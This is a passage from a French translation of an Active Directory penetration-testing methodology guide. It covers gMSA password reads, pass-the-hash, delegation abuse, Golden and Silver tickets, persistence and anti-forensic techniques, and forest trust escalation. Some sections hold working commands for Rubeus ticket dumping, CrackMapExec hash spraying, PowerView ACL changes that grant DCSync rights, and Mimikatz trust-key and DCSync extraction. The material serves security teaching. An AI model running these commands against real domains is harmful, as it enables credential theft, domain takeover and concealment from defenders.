Après avoir compromis le principal ordinateur, cartographiez ses appartenances aux groupes imbriqués et ses droits sortants. En particulier, les principaux nommés dans le descripteur de sécurité `msDS-GroupMSAMembership` d’un gMSA peuvent lire `msDS-ManagedPassword` ; La sortie `--gmsa` de NetExec indique les principaux autorisés et renvoie le hachage NT actuel lorsque l’ordinateur utilisé pour l’authentification est autorisé.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Enumerate gMSAs and their password readers with the initial user
netexec ldap dc.corp.local -u auditor -p 'Password!' --gmsa

# Re-query as the compromised computer through Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k --gmsa
```

Évaluez ensuite le gMSA récupéré comme n’importe quels autres identifiants : examinez les appartenances aux groupes locaux et du domaine, les droits d’ouverture de session, les SPN, la délégation et les services accessibles avant de tenter le pass-the-hash. Cette méthode de récupération fondée sur les ACL est distincte de [Golden gMSA/dMSA](golden-dmsa-gmsa.md), qui dérive les mots de passe gérés après la compromission de la clé racine KDS.<sup>[[20]](#references)</sup>

Un principal ordinateur peut également exercer un contrôle sortant sur d’autres objets ordinateur ou groupes. Après en avoir obtenu un, examinez séparément ses appartenances imbriquées et ses ACL effectives : un droit d’écriture sur un autre objet ordinateur peut permettre de modifier un compte, et les droits liés à l’appartenance à un groupe peuvent ouvrir l’accès à un rôle de connexion. Un indicateur de compte intermédiaire, une convention de nommage prévisible ou une relation `GenericWrite` ne suffisent pas à prouver l’intégralité du chemin.

Une copie lisible d’un blob `msDS-ManagedPassword` dans un fichier, un partage ou une sauvegarde constitue une voie d’exposition distincte : l’ACL de lecture LDAP ne protège pas une copie stockée ailleurs. Vérifiez qu’il s’agit bien d’un blob de mot de passe géré avant de l’interpréter, et distinguez ce cas d’une lecture LDAP autorisée et de la dérivation d’une clé racine KDS.

### <span class="translation-source-anchor" id="kerberoast"></span>Kerberoasting

Le Kerberoasting consiste à obtenir des **tickets TGS** utilisés par des services associés à des comptes utilisateur et à casser leur chiffrement, fondé sur les mots de passe des utilisateurs, **hors ligne**.

Pour en savoir plus :


{{#ref}}
kerberoast.md
{{#endref}}

### <span class="translation-source-anchor" id="remote-connection-rdp-ssh-ftp-win-rm-etc"></span>Connexion à distance (RDP, SSH, FTP, Win-RM, etc.)

Une fois que vous avez obtenu des identifiants, vous pouvez vérifier si vous avez accès à une **machine**. Pour cela, vous pouvez utiliser **CrackMapExec** afin de tenter de vous connecter à plusieurs serveurs avec différents protocoles, en fonction des ports détectés lors de vos scans.

### <span class="translation-source-anchor" id="local-privilege-escalation"></span>Élévation de privilèges locale

Si vous avez compromis des identifiants ou une session en tant qu’utilisateur standard du domaine et pouvez accéder à **n’importe quelle machine du domaine**, cherchez un moyen d’**élever vos privilèges localement et de collecter des identifiants**. Des privilèges d’administrateur local peuvent vous permettre d’**extraire les hachages d’autres utilisateurs** de la mémoire (LSASS) et du stockage local (SAM).

Ce livre contient une page complète consacrée à l’[**élévation de privilèges locale sous Windows**](../windows-local-privilege-escalation/index.html) et une [**liste de contrôle**](../checklist-windows-privilege-escalation.md). N’oubliez pas non plus d’utiliser [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite).

### <span class="translation-source-anchor" id="current-session-tickets"></span>Tickets de la session actuelle

Il est très **peu probable** que vous trouviez des **tickets** de l’utilisateur actuel vous **donnant le droit d’accéder** à des ressources inattendues, mais vous pouvez vérifier :

```bash
## List all tickets (if not admin, only current user tickets)
.\Rubeus.exe triage
## Dump the interesting one by luid
.\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
[IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String("<BASE64_TICKET>"))
```

### <span class="translation-source-anchor" id="ntlm-relay-1"></span>Relais NTLM

Avec des identifiants de domaine ou une session utilisateur, réexaminez les [**attaques par relais**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) NTLM : les techniques d’énumération authentifiée et de coercition peuvent révéler des chemins de relais qui n’étaient pas accessibles lors de la reconnaissance sans authentification.

### <span class="translation-source-anchor" id="looks-for-creds-in-computer-shares--smb-shares"></span>Recherche d’identifiants dans les partages d’ordinateurs | Partages SMB

Maintenant que vous disposez d’identifiants de base, vous devriez vérifier si vous pouvez **trouver** des **fichiers intéressants partagés au sein de l’AD**. Vous pouvez le faire manuellement, mais c’est une tâche très fastidieuse et répétitive (surtout si vous trouvez des centaines de documents à examiner).

[**Suivez ce lien pour découvrir les outils que vous pouvez utiliser.**](../../network-services-pentesting/pentesting-smb/index.html#domain-shared-folders-search)

### <span class="translation-source-anchor" id="steal-ntlm-creds-1"></span>Vol d’identifiants NTLM

Si vous pouvez **accéder à d’autres PC ou partages** , vous pouvez **déposer des fichiers** (comme un fichier SCF) qui, s’ils sont consultés, **déclencheront une authentification NTLM vers vous** . Vous pourrez ainsi **voler** le **défi NTLM** pour le casser :


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="cve-2021-1675cve-2021-34527-printnightmare"></span>CVE-2021-1675/CVE-2021-34527 Cauchemar d’impression

Cette vulnérabilité permettait à tout utilisateur authentifié de **compromettre le contrôleur de domaine**.


{{#ref}}
printnightmare.md
{{#endref}}

## <span class="translation-source-anchor" id="privilege-escalation-on-active-directory-with-privileged-credentialssession"></span>Élévation de privilèges dans Active Directory AVEC des identifiants ou une session privilégiés

**Pour les techniques suivantes, un utilisateur de domaine standard ne suffit pas : vous avez besoin de privilèges ou d’identifiants spéciaux pour mener ces attaques.**

### <span class="translation-source-anchor" id="hash-extraction"></span>Extraction des hachages

Vous avez, espérons-le, réussi à **compromettre un compte administrateur local** à l’aide de [AsRepRoast](asreproast.md), de [Password Spraying](password-spraying.md), de [Kerberoast](kerberoast.md), de [Responder](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md), y compris le relais, d’[EvilSSDP](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md), ou en [élevant les privilèges localement](../windows-local-privilege-escalation/index.html).\
Ensuite, il est temps d’extraire tous les hachages de la mémoire et du système local.\
[**Lisez cette page sur les différentes façons d’obtenir les hachages.**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

### Pass-the-Hash

**Une fois que vous avez le hachage d’un utilisateur**, vous pouvez l’utiliser pour **usurper son identité** .\
Vous devez utiliser un **outil** qui va **effectuer** l’**authentification NTLM à l’aide de** ce **hachage**, **ou** créer une nouvelle **sessionlogon** et **injecter** ce **hachage** dans **LSASS**, de sorte que ce **hachage sera utilisé** lors de toute **authentification NTLM** . C’est ce que fait mimikatz avec cette dernière méthode.\
[**Lisez cette page pour en savoir plus.**](../ntlm/index.html#pass-the-hash)

### <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Overpass-the-Hash/Pass-the-Key

Cette attaque vise à **utiliser le hachage NTLM de l’utilisateur pour demander des tickets Kerberos**, comme solution de remplacement à la méthode courante Pass-the-Hash via le protocole NTLM. Elle peut donc être particulièrement **utile dans les réseaux où le protocole NTLM est désactivé** et où seul **Kerberos est autorisé** comme protocole d’authentification.


{{#ref}}
over-pass-the-hash-pass-the-key.md
{{#endref}}

### Pass-the-Ticket

Dans la méthode d’attaque **Pass-the-Ticket (PTT)** , les attaquants **volent le ticket d’authentification d’un utilisateur** plutôt que son mot de passe ou ses hachages. Ce ticket volé est ensuite utilisé pour **usurper l’identité de l’utilisateur** et obtenir un accès non autorisé aux ressources et aux services du réseau.


{{#ref}}
pass-the-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="credentials-reuse"></span>Réutilisation des identifiants

Si vous avez le **hachage** ou le **mot de passe** d’un **administrateur local**, vous devriez essayer de vous **connecter localement** à d’autres **PC** avec ces identifiants.

```bash
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

> [!WARNING]
> Notez que cette méthode est assez **bruyante** et que **LAPS** permettrait de l’**atténuer** .

### <span class="translation-source-anchor" id="mssql-abuse--trusted-links"></span>Abus de MSSQL et liens de confiance

Si un utilisateur dispose des privilèges nécessaires pour **accéder à des instances MSSQL**, il pourrait s’en servir pour **exécuter des commandes** sur l’hôte MSSQL (si le service s’exécute en tant que SA), **voler** le **hachage** NetNTLM, voire lancer une **attaque** par **relais**.\
Si une instance MSSQL est approuvée par une autre instance au moyen d’un lien de base de données, un utilisateur disposant de privilèges sur la base de données liée peut éventuellement **exploiter cette relation de confiance pour exécuter des requêtes sur l’autre instance**. Ces relations d’approbation peuvent être chaînées et finir par mener à une base de données mal configurée dans laquelle l’utilisateur peut exécuter des commandes.\
**Les liens entre les bases de données fonctionnent même à travers les relations d’approbation entre forêts.**


{{#ref}}
abusing-ad-mssql.md
{{#endref}}

### <span class="translation-source-anchor" id="it-assetdeployment-platforms-abuse"></span>Abus des plateformes de gestion et de déploiement des ressources informatiques

Les suites tierces d’inventaire et de déploiement exposent souvent des moyens puissants d’accéder aux identifiants et d’exécuter du code. Voir :

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

{{#ref}}
lansweeper-security.md
{{#endref}}

### <span class="translation-source-anchor" id="unconstrained-delegation"></span>Délégation non contrainte

Si vous trouvez un objet Computer avec l’attribut [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) et que vous disposez de privilèges de domaine sur l’ordinateur, vous pourrez extraire de la mémoire les TGT de tous les utilisateurs qui se connectent à l’ordinateur.\
Ainsi, si un **administrateur du domaine se connecte à l’ordinateur**, vous pourrez extraire son TGT et usurper son identité à l’aide de [Pass the Ticket](pass-the-ticket.md).\
Grâce à la délégation contrainte, vous pourriez même **compromettre automatiquement un serveur d’impression** (espérons qu’il s’agisse d’un contrôleur de domaine).


{{#ref}}
unconstrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="constrained-delegation"></span>Délégation contrainte

Si un utilisateur ou un ordinateur est autorisé à utiliser la « délégation contrainte », il pourra **usurper l’identité de n’importe quel utilisateur pour accéder à certains services sur un ordinateur**.\
Ensuite, si vous **compromettez le hachage** de cet utilisateur ou ordinateur, vous pourrez **usurper l’identité de n’importe quel utilisateur** (y compris des administrateurs du domaine) pour accéder à certains services.


{{#ref}}
constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="resourced-based-constrain-delegation"></span>Délégation contrainte basée sur les ressources

Disposer du privilège **WRITE** sur un objet Active Directory d’un ordinateur distant permet d’obtenir une exécution de code avec des **privilèges élevés** :


{{#ref}}
resource-based-constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="permissionsacls-abuse"></span>Abus des autorisations et des ACL

L’utilisateur compromis peut disposer de **privilèges intéressants sur certains objets du domaine** , qui pourraient vous permettre de **vous déplacer** latéralement ou d’**élever** vos privilèges.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="printer-spooler-service-abuse"></span>Abus du service Spooler d’impression

La découverte d’un **service Spooler à l’écoute** dans le domaine peut être **exploitée** pour **obtenir de nouveaux identifiants** et **élever ses privilèges**.


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="third-party-sessions-abuse"></span>Abus des sessions d’autres utilisateurs

Si **d’autres utilisateurs** **accèdent** à la machine **compromise** , il est possible de **récupérer des identifiants en mémoire** et même **d’injecter des balises dans leurs processus** pour usurper leur identité.\
Les utilisateurs accèdent généralement au système via RDP ; voici donc comment mener quelques attaques sur les sessions RDP d’autres utilisateurs :


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### LAPS

**LAPS** fournit un système de gestion du **mot de passe de l’administrateur local** sur les ordinateurs joints au domaine, qui garantit qu’il est **aléatoire**, unique et fréquemment **modifié**. Ces mots de passe sont stockés dans Active Directory et l’accès est contrôlé par des ACL afin de le réserver aux utilisateurs autorisés. Avec des autorisations suffisantes pour accéder à ces mots de passe, il devient possible de pivoter vers d’autres ordinateurs.


{{#ref}}
laps.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-theft"></span>Vol de certificats

Pour en savoir plus sur l’inscription AD CS, le mappage des certificats et l’énumération avant de procéder au vol de certificats ou à l’abus de modèles, consultez la [présentation des certificats AD](ad-certificates.md).

**La collecte de certificats** sur la machine compromise peut permettre d’élever ses privilèges dans l’environnement :


{{#ref}}
ad-certificates/certificate-theft.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-templates-abuse"></span>Abus des modèles de certificats

Si des **modèles vulnérables** sont configurés, il est possible d’en abuser pour élever ses privilèges :


{{#ref}}
ad-certificates/domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="post-exploitation-with-high-privilege-account"></span>Post-exploitation avec un compte à privilèges élevés

### <span class="translation-source-anchor" id="dumping-domain-credentials"></span>Extraction des identifiants du domaine

Une fois que vous avez obtenu les privilèges **Administrateur du domaine** , ou mieux encore **Administrateur de l’entreprise** , vous pouvez **extraire** la **base de données du domaine** : _ntds.dit_.

[**Vous trouverez ici davantage d’informations sur l’attaque DCSync**](dcsync.md).

[**Vous trouverez ici davantage d’informations sur la façon de voler le fichier NTDS.dit**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

Une archive de sauvegarde lisible contenant `ntds.dit` ainsi que la ruche `SYSTEM` doit être considérée comme du matériel de l’annuaire exposé, même avant son extraction. Un hachage de mot de passe obsolète ne rend pas les autres attributs de l’objet inoffensifs : des champs comme `description` peuvent contenir des identifiants ou des notes opérationnelles. Examinez d’abord les noms des éléments de l’archive et évitez d’inclure le contenu de la base de données extraite dans les sorties d’énumération habituelles.

### <span class="translation-source-anchor" id="privesc-as-persistence"></span>Élévation de privilèges comme mécanisme de persistance

Certaines des techniques présentées précédemment peuvent servir à assurer la persistance.\
Par exemple, vous pourriez :

- Rendre les utilisateurs vulnérables à [**Kerberoast**](kerberoast.md)

  ```bash
  Set-DomainObject -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}r
  ```

- Rendre les utilisateurs vulnérables à [**ASREPRoast**](asreproast.md)

  ```bash
  Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
  ```

- Accorder à un utilisateur les privilèges [**DCSync**](#dcsync)

  ```bash
  Add-DomainObjectAcl -TargetIdentity "DC=SUB,DC=DOMAIN,DC=LOCAL" -PrincipalIdentity bfarmer -Rights DCSync
  ```

### <span class="translation-source-anchor" id="silver-ticket"></span>Ticket d’argent

L’**attaque Silver Ticket** crée un **ticket Ticket Granting Service (TGS) légitime** pour un service spécifique à l’aide du **hachage NTLM** (par exemple, le **hachage du compte de l’ordinateur**). Cette méthode est utilisée pour **accéder aux privilèges du service**.


{{#ref}}
silver-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="golden-ticket"></span>Ticket d’or

Une **attaque Golden Ticket** consiste pour un attaquant à obtenir le **hachage NTLM du compte krbtgt** dans un environnement Active Directory (AD). Ce compte est particulier, car il sert à signer tous les **tickets d’octroi de tickets (TGT)**, indispensables à l’authentification au sein du réseau AD.

Une fois que l’attaquant a obtenu ce hachage, il peut créer des **TGT** pour n’importe quel compte de son choix (attaque par ticket d’argent).


{{#ref}}
golden-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="diamond-ticket"></span>Ticket diamant

Ils ressemblent à des tickets dorés, mais sont forgés de manière à **contourner les mécanismes courants de détection des tickets dorés.**


{{#ref}}
diamond-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-account-persistence"></span>**Persistance de compte par certificats**

**Posséder les certificats d’un compte ou pouvoir les demander** est un très bon moyen de conserver un accès au compte de l’utilisateur (même s’il change de mot de passe) :


{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-domain-persistence"></span>**Persistance dans le domaine par certificats**

**Les certificats permettent également de maintenir des privilèges élevés au sein du domaine :**


{{#ref}}
ad-certificates/domain-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="adminsdholder-group"></span>Groupe AdminSDHolder

L’objet **AdminSDHolder** d’Active Directory garantit la sécurité des **groupes privilégiés** (tels que Domain Admins et Enterprise Admins) en appliquant une **liste de contrôle d’accès (ACL)** standard à ces groupes afin d’empêcher les modifications non autorisées. Cependant, cette fonctionnalité peut être exploitée : si un attaquant modifie l’ACL d’AdminSDHolder pour accorder un accès complet à un utilisateur ordinaire, celui-ci obtient un contrôle étendu sur tous les groupes privilégiés. Cette mesure de sécurité, conçue pour protéger, peut donc se retourner contre son objectif et permettre un accès injustifié si elle n’est pas étroitement surveillée.

[**Plus d’informations sur le groupe AdminDSHolder ici.**](privileged-groups-and-token-privileges.md#adminsdholder-group)

### <span class="translation-source-anchor" id="dsrm-credentials"></span>Identifiants DSRM

Sur chaque **contrôleur de domaine (DC)**, il existe un compte d’**administrateur local** . En obtenant des droits d’administrateur sur une telle machine, il est possible d’extraire le hachage de l’administrateur local avec **mimikatz**. Ensuite, une modification du registre est nécessaire pour **activer l’utilisation de ce mot de passe**, ce qui permet d’accéder à distance au compte d’administrateur local.


{{#ref}}
dsrm-credentials.md
{{#endref}}

### <span class="translation-source-anchor" id="acl-persistence"></span>Persistance par ACL

Vous pourriez **accorder** à un **utilisateur** des **autorisations spéciales** sur certains objets spécifiques du domaine, afin de lui permettre d’**élever ses privilèges ultérieurement**.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="security-descriptors"></span>Descripteurs de sécurité

Les **descripteurs de sécurité** servent à **stocker** les **autorisations** qu’un **objet** détient **sur** un **objet**. Si vous pouvez simplement **apporter** un **petit changement** au **descripteur de sécurité** d’un objet, vous pouvez obtenir des privilèges très intéressants sur celui-ci sans avoir besoin d’appartenir à un groupe privilégié.


{{#ref}}
security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="dynamic-objects-anti-forensics--evasion"></span>Objets dynamiques : anti-analyse forensique et évasion

Abusez de la classe auxiliaire `dynamicObject` pour créer des principaux/GPO/enregistrements DNS à courte durée de vie avec `entryTTL`/`msDS-Entry-Time-To-Die` ; ils s’autosuppriment sans tombstones, effaçant les preuves LDAP tout en laissant des SID orphelins, des références `gPLink` rompues ou des réponses DNS mises en cache (par exemple, une pollution des ACE d’AdminSDHolder ou des redirections DNS intégrées à AD malveillantes via `gPCFileSysPath`).

{{#ref}}
ad-dynamic-objects-anti-forensics.md
{{#endref}}

### <span class="translation-source-anchor" id="skeleton-key"></span>Clé squelette

Modifiez **LSASS** en mémoire pour établir un **mot de passe universel**, donnant accès à tous les comptes du domaine.


{{#ref}}
skeleton-key.md
{{#endref}}

### <span class="translation-source-anchor" id="custom-ssp"></span>SSP personnalisé

[Découvrez ici ce qu’est un SSP (Security Support Provider).](../authentication-credentials-uac-and-efs/index.html#security-support-provider-interface-sspi)\
Vous pouvez créer votre **propre SSP** pour **capturer** en **texte clair** les **identifiants** utilisés pour accéder à la machine.


{{#ref}}
custom-ssp.md
{{#endref}}

### DCShadow

Il enregistre un **nouveau contrôleur de domaine** dans AD et l’utilise pour **pousser des attributs** (SIDHistory, SPN…) sur les objets spécifiés, **sans** laisser de **journaux** concernant les **modifications**. Vous **devez disposer des privilèges DA** et vous trouver dans le **domaine racine**.\
Notez que si vous utilisez des données incorrectes, des journaux plutôt compromettants apparaîtront.


{{#ref}}
dcshadow.md
{{#endref}}

### <span class="translation-source-anchor" id="laps-persistence"></span>Persistance avec LAPS

Nous avons précédemment vu comment élever ses privilèges si vous avez **des droits suffisants pour lire les mots de passe LAPS**. Cependant, ces mots de passe peuvent également servir à **maintenir la persistance**.\
À consulter :


{{#ref}}
laps.md
{{#endref}}

## <span class="translation-source-anchor" id="forest-privilege-escalation---domain-trusts"></span>Élévation de privilèges dans une forêt – relations d’approbation entre domaines

Microsoft considère la **forêt** comme la limite de sécurité. Cela signifie que **la compromission d’un seul domaine peut potentiellement entraîner celle de toute la forêt**.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="basic-information"></span>Informations de base

Une [**relation d’approbation entre domaines**](<http://technet.microsoft.com/en-us/library/cc759554(v=ws.10).aspx>) est un mécanisme de sécurité qui permet à un utilisateur d’un **domaine** d’accéder aux ressources d’un autre **domaine**. Elle établit essentiellement un lien entre les systèmes d’authentification des deux domaines, permettant aux vérifications d’authentification de s’effectuer de manière transparente. Lorsque des domaines établissent une relation d’approbation, ils échangent et conservent des **clés** spécifiques dans leurs **contrôleurs de domaine (DC)**, indispensables à l’intégrité de cette relation.

Dans un scénario classique, si un utilisateur souhaite accéder à un service dans un **domaine approuvé**, il doit d’abord demander un ticket spécial appelé **TGT inter-royaumes** au contrôleur de domaine de son propre domaine. Ce TGT est chiffré avec une **clé** partagée sur laquelle les deux domaines se sont entendus. L’utilisateur présente ensuite ce TGT au **contrôleur de domaine du domaine approuvé** afin d’obtenir un ticket de service (**TGS**). Après validation du TGT inter-royaumes par le contrôleur de domaine du domaine approuvé, celui-ci émet un TGS qui accorde à l’utilisateur l’accès au service.

**Étapes** :

1. Un **ordinateur client** du **domaine 1** lance le processus en utilisant son **hachage NTLM** pour demander un **ticket d’octroi de tickets (TGT)** à son **contrôleur de domaine (DC1)**.
2. DC1 émet un nouveau TGT si le client est correctement authentifié.
3. Le client demande ensuite un **TGT inter-royaumes** au DC1, nécessaire pour accéder aux ressources du **domaine 2**.
4. Le TGT inter-royaumes est chiffré avec une **clé d’approbation** partagée entre le DC1 et le DC2 dans le cadre de l’approbation bidirectionnelle entre les domaines.
5. Le client présente le TGT inter-royaumes au **contrôleur de domaine du domaine 2 (DC2)**.
6. Le DC2 vérifie le TGT inter-royaumes à l’aide de sa clé d’approbation partagée et, s’il est valide, émet un **ticket de service (TGS)** pour le serveur du domaine 2 auquel le client souhaite accéder.
7. Enfin, le client présente ce TGS au serveur, qui est chiffré avec le hachage du compte du serveur, afin d’accéder au service du domaine 2.

### <span class="translation-source-anchor" id="different-trusts"></span>Différents types d’approbation

Il est important de noter qu’**une approbation peut être unidirectionnelle ou bidirectionnelle**. Dans le cas d’une approbation bidirectionnelle, les deux domaines se font mutuellement confiance, tandis que dans le cas d’une approbation **unidirectionnelle** , l’un des domaines est le domaine **approuvé** et l’autre, le domaine **qui approuve** . Dans ce dernier cas, **vous ne pourrez accéder aux ressources du domaine qui approuve qu’à partir du domaine approuvé**.

Si le domaine A fait confiance au domaine B, A est le domaine qui approuve et B, le domaine approuvé. De plus, dans le **domaine A**, il s’agit d’une **approbation sortante** ; et dans le **domaine B**, d’une **approbation entrante**.

**Différentes relations d’approbation**

- **Approbations parent-enfant** : il s’agit d’une configuration courante au sein d’une même forêt, où un domaine enfant bénéficie automatiquement d’une approbation transitive bidirectionnelle avec son domaine parent. En substance, cela signifie que les demandes d’authentification peuvent circuler sans difficulté entre le parent et l’enfant.
- **Approbations par lien transversal** : également appelées « approbations raccourcies », elles sont établies entre des domaines enfants afin d’accélérer les processus d’aiguillage. Dans les forêts complexes, les demandes d’authentification doivent généralement remonter jusqu’à la racine de la forêt, puis redescendre vers le domaine cible. La création de liens transversaux raccourcit le parcours, ce qui est particulièrement avantageux dans les environnements géographiquement dispersés.
- **Approbations externes** : elles sont configurées entre des domaines différents et sans lien entre eux, et sont par nature non transitives. Selon la [documentation de Microsoft](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>), les approbations externes sont utiles pour accéder aux ressources d’un domaine situé en dehors de la forêt actuelle et qui n’est pas relié par une approbation de forêt. Le filtrage des SID renforce la sécurité des approbations externes.
- **Approbations de racine d’arborescence** : ces approbations sont automatiquement établies entre le domaine racine de la forêt et une nouvelle racine d’arborescence. Bien qu’elles soient peu courantes, les approbations de racine d’arborescence sont importantes pour ajouter de nouvelles arborescences de domaines à une forêt, leur permettant de conserver un nom de domaine unique et garantissant la transitivité bidirectionnelle. Vous trouverez plus d’informations dans le [guide de Microsoft](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>).
- **Approbations de forêt** : ce type d’approbation transitive bidirectionnelle relie deux domaines racines de forêt et applique également le filtrage des SID afin de renforcer la sécurité.
- **Approbations MIT** : ces approbations sont établies avec des domaines Kerberos non Windows conformes à la norme [RFC4120](https://tools.ietf.org/html/rfc4120). Elles sont un peu plus spécialisées et s’adressent aux environnements nécessitant une intégration avec des systèmes basés sur Kerberos en dehors de l’écosystème Windows.

#### <span class="translation-source-anchor" id="other-differences-in-trusting-relationships"></span>Autres différences entre les **relations d’approbation**

- Une relation d’approbation peut également être **transitive** (A approuve B, B approuve C, donc A approuve C) ou **non transitive**.
- Une relation d’approbation peut être configurée comme une **approbation bidirectionnelle** (les deux se font mutuellement confiance) ou comme une **approbation unidirectionnelle** (un seul des deux approuve l’autre).

### <span class="translation-source-anchor" id="attack-path"></span>Chemin d’attaque

1. **Énumérer** les relations d’approbation
2. Vérifiez si un **principal de sécurité** (utilisateur/groupe/ordinateur) a **accès** aux ressources de l’**autre domaine**, éventuellement via des entrées ACE ou en faisant partie de groupes de l’autre domaine. Recherchez les **relations entre domaines** (c’est probablement pour cela que la relation d’approbation a été créée).
   1. Dans ce cas, kerberoast pourrait être une autre option.
3. **Compromettre** les **comptes** pouvant **pivoter** entre les domaines.

Les attaquants peuvent accéder aux ressources d’un autre domaine par trois mécanismes principaux :

- **Appartenance à un groupe local** : des principaux peuvent être ajoutés à des groupes locaux sur des machines, comme le groupe « Administrateurs » sur un serveur, ce qui leur confère un contrôle important sur cette machine.
- **Appartenance à un groupe d’un domaine étranger** : les principaux peuvent également être membres de groupes au sein du domaine étranger. Toutefois, l’efficacité de cette méthode dépend de la nature de la relation d’approbation et de la portée du groupe.
- **Listes de contrôle d’accès (ACL)** : les principaux peuvent être spécifiés dans une **ACL**, notamment en tant qu’entités dans des **ACE** au sein d’une **DACL**, ce qui leur donne accès à des ressources spécifiques. Pour ceux qui souhaitent approfondir le fonctionnement des ACL, DACL et ACE, le livre blanc intitulé « [An ACE Up The Sleeve](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf) » est une ressource précieuse.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="find-external-usersgroups-with-permissions"></span>Trouver les utilisateurs/groupes externes disposant d’autorisations

Vous pouvez vérifier **`CN=<user_SID>,CN=ForeignSecurityPrincipals,DC=domain,DC=com`** pour trouver les principaux de sécurité étrangers dans le domaine. Il s’agira d’utilisateurs/groupes d’un **domaine/forêt externe**.

Vous pouvez vérifier cela dans **Bloodhound** ou avec PowerView :

```powershell
# Get users that are i groups outside of the current domain
Get-DomainForeignUser

# Get groups inside a domain with users our
Get-DomainForeignGroupMember
```

### <span class="translation-source-anchor" id="child-to-parent-forest-privilege-escalation"></span>Élévation de privilèges d’un enfant vers le parent de la forêt

```bash
# From PowerView
Get-DomainTrust

SourceName      : sub.domain.local    --> current domain
TargetName      : domain.local        --> foreign domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : WITHIN_FOREST       --> WITHIN_FOREST: Both in the same forest
TrustDirection  : Bidirectional       --> Trust direction (2ways in this case)
WhenCreated     : 2/19/2021 1:28:00 PM
WhenChanged     : 2/19/2021 1:28:00 PM
```

Autres moyens d’énumérer les relations d’approbation de domaine :

```bash
# Get DCs
nltest /dsgetdc:<DOMAIN>

# Get all domain trusts
nltest /domain_trusts /all_trusts /v

# Get all trust of a domain
nltest /dclist:sub.domain.local
nltest /server:dc.sub.domain.local /domain_trusts /all_trusts
```

> [!WARNING]
> Il existe **2 clés d’approbation**, l’une pour _Enfant --> Parent_ et l’autre pour _Parent_ --> _Enfant_.\
> Vous pouvez récupérer celle utilisée par le domaine actuel avec :
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
> Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\mcorp$"'
> ```

#### <span class="translation-source-anchor" id="sid-history-injection"></span>Injection de SID-History

Élevez vos privilèges au niveau d’administrateur d’entreprise dans le domaine enfant/parent en abusant de la relation d’approbation par injection de SID-History :


{{#ref}}
sid-history-injection.md
{{#endref}}

#### <span class="translation-source-anchor" id="exploit-writeable-configuration-nc"></span>Exploiter un NC Configuration accessible en écriture

Il est essentiel de comprendre comment le contexte de nommage Configuration (NC) peut être exploité. Le NC Configuration sert de référentiel central pour les données de configuration de l’ensemble d’une forêt dans les environnements Active Directory (AD). Ces données sont répliquées sur chaque contrôleur de domaine (DC) de la forêt, les DC inscriptibles conservant une copie inscriptible de la NC de configuration. Pour exploiter cette situation, il faut disposer de **privilèges SYSTEM sur un DC**, de préférence un DC enfant.

**Lier un GPO au site du DC racine**

Le conteneur Sites de la NC de configuration contient des informations sur les sites de tous les ordinateurs joints au domaine dans la forêt AD. En opérant avec des privilèges SYSTEM sur n’importe quel DC, les attaquants peuvent lier des GPO aux sites du DC racine. Cette action peut compromettre le domaine racine en manipulant les stratégies appliquées à ces sites.

Pour des informations approfondies, on peut consulter les recherches sur [Contourner le filtrage SID](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4).<sup>[[12]](#references)</sup> Pour une procédure pratique de liaison à un site depuis un contrôleur de domaine enfant, consultez [la liaison interdomaines de GPO de site](acl-persistence-abuse/#cross-domain-site-gpo-linking-from-a-child-dc).

**Compromettre n’importe quel gMSA de la forêt**

